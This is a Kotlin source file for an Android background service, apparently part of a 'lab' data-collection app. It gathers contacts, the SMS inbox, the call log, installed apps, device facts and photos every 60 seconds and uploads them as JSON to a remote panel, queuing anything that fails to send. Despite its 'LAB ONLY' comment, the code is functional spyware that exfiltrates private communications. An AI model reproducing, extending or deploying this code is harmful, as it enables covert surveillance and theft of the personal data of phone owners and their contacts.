package com.lab.ctrl

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.CallLog
import android.provider.ContactsContract
import androidx.core.app.NotificationCompat
import org.json.JSONArray
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

/**
 * LAB ONLY — runs on a device you own and uploads to a panel you run.
 *
 * Collects: device facts, installed apps, contacts, SMS inbox, call log, and
 * recent photo thumbnails. Interval 60 s, foreground service, START_STICKY.
 *
 * Every step reports its own success/failure to SharedPreferences so the app
 * screen can show *why* a run was empty instead of failing silently.
 */
class ExfilService : Service() {

    companion object {
        /** Lets the activity show the right button without querying the OS. */
        @Volatile
        var isRunning = false
            private set
    }

    private val handler = Handler(Looper.getMainLooper())
    private var running = false

    private val interval = 60_000L
    private val channel = "lab"

    private val poller = object : Runnable {
        override fun run() {
            Thread {
                sync()
                handler.postDelayed(this, interval)
            }.start()
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, id: Int): Int {
        isRunning = true
        startForeground(1, notification())

        if (!running) {
            running = true
            handler.post(poller)
        } else {
            // "Sync now" while already running
            Thread { sync() }.start()
        }
        return START_STICKY
    }

    private fun notification(): android.app.Notification {
        if (Build.VERSION.SDK_INT >= 26) {
            getSystemService(NotificationManager::class.java).createNotificationChannel(
                NotificationChannel(channel, "Lab sync", NotificationManager.IMPORTANCE_LOW)
            )
        }

        val open = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java),
            if (Build.VERSION.SDK_INT >= 23) PendingIntent.FLAG_IMMUTABLE else 0
        )

        return NotificationCompat.Builder(this, channel)
            .setContentTitle("Lab sync running")
            .setContentText("Sending to ${Config.base(this)} every 60 s")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .setContentIntent(open)
            .build()
    }

    // ---------------------------------------------------------------- collection

    private fun sync() {
        val report = StringBuilder()
        var ok = 0
        var bad = 0

        // anything left over from an outage goes first, oldest payload first
        try {
            Outbox.flush(this)
        } catch (_: Exception) {
        }

        fun step(name: String, block: () -> Int) {
            try {
                val n = block()
                ok++
                report.append("$name: $n ok\n")
            } catch (e: Exception) {
                bad++
                report.append("$name: FAIL ${e.message}\n")
            }
        }

        step("device")   { DeviceCollector.sync(this) }
        step("apps")     { AppsCollector.sync(this) }
        step("contacts") { uploadContacts() }
        step("sms")      { uploadSms() }
        step("calllog")  { uploadCallLog() }
        step("photos")   { PhotoCollector.sync(this) }

        val queued = Outbox.pending(this)
        if (queued > 0) report.append("queued: $queued waiting for the panel\n")
        Config.note(this, "outbox", queued.toString())

        val t = SimpleDateFormat("HH:mm:ss", Locale.US).format(Date())
        Config.note(this, "last_sync", "$t  ($ok ok, $bad failed)")
        Config.note(this, "last_status", report.toString().trim())
    }

    private fun uploadContacts(): Int {
        val arr = JSONArray()
        contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER
            ), null, null, null
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("name", c.getString(0) ?: "")
                    put("phone", c.getString(1) ?: "")
                })
            }
        }
        Http.post(this, "/api/contacts", arr.toString())
        return arr.length()
    }

    private fun uploadSms(): Int {
        val arr = JSONArray()
        contentResolver.query(
            Uri.parse("content://sms/inbox"),
            arrayOf("address", "body", "date"), null, null, "date DESC"
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("address", c.getString(0) ?: "")
                    put("body", c.getString(1) ?: "")
                    put("date", c.getString(2) ?: "")
                })
            }
        }
        Http.post(this, "/api/sms", arr.toString())
        return arr.length()
    }

    private fun uploadCallLog(): Int {
        val arr = JSONArray()
        contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            arrayOf(
                CallLog.Calls.NUMBER,
                CallLog.Calls.TYPE,
                CallLog.Calls.DURATION,
                CallLog.Calls.DATE,
                CallLog.Calls.CACHED_NAME
            ), null, null, "${CallLog.Calls.DATE} DESC"
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("number", c.getString(0) ?: "")
                    put("type", c.getInt(1))
                    put("duration", c.getLong(2))
                    put("date", c.getLong(3))
                    put("name", c.getString(4) ?: "")
                })
            }
        }
        Http.post(this, "/api/calllog", arr.toString())
        return arr.length()
    }

    override fun onDestroy() {
        isRunning = false
        handler.removeCallbacks(poller)
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
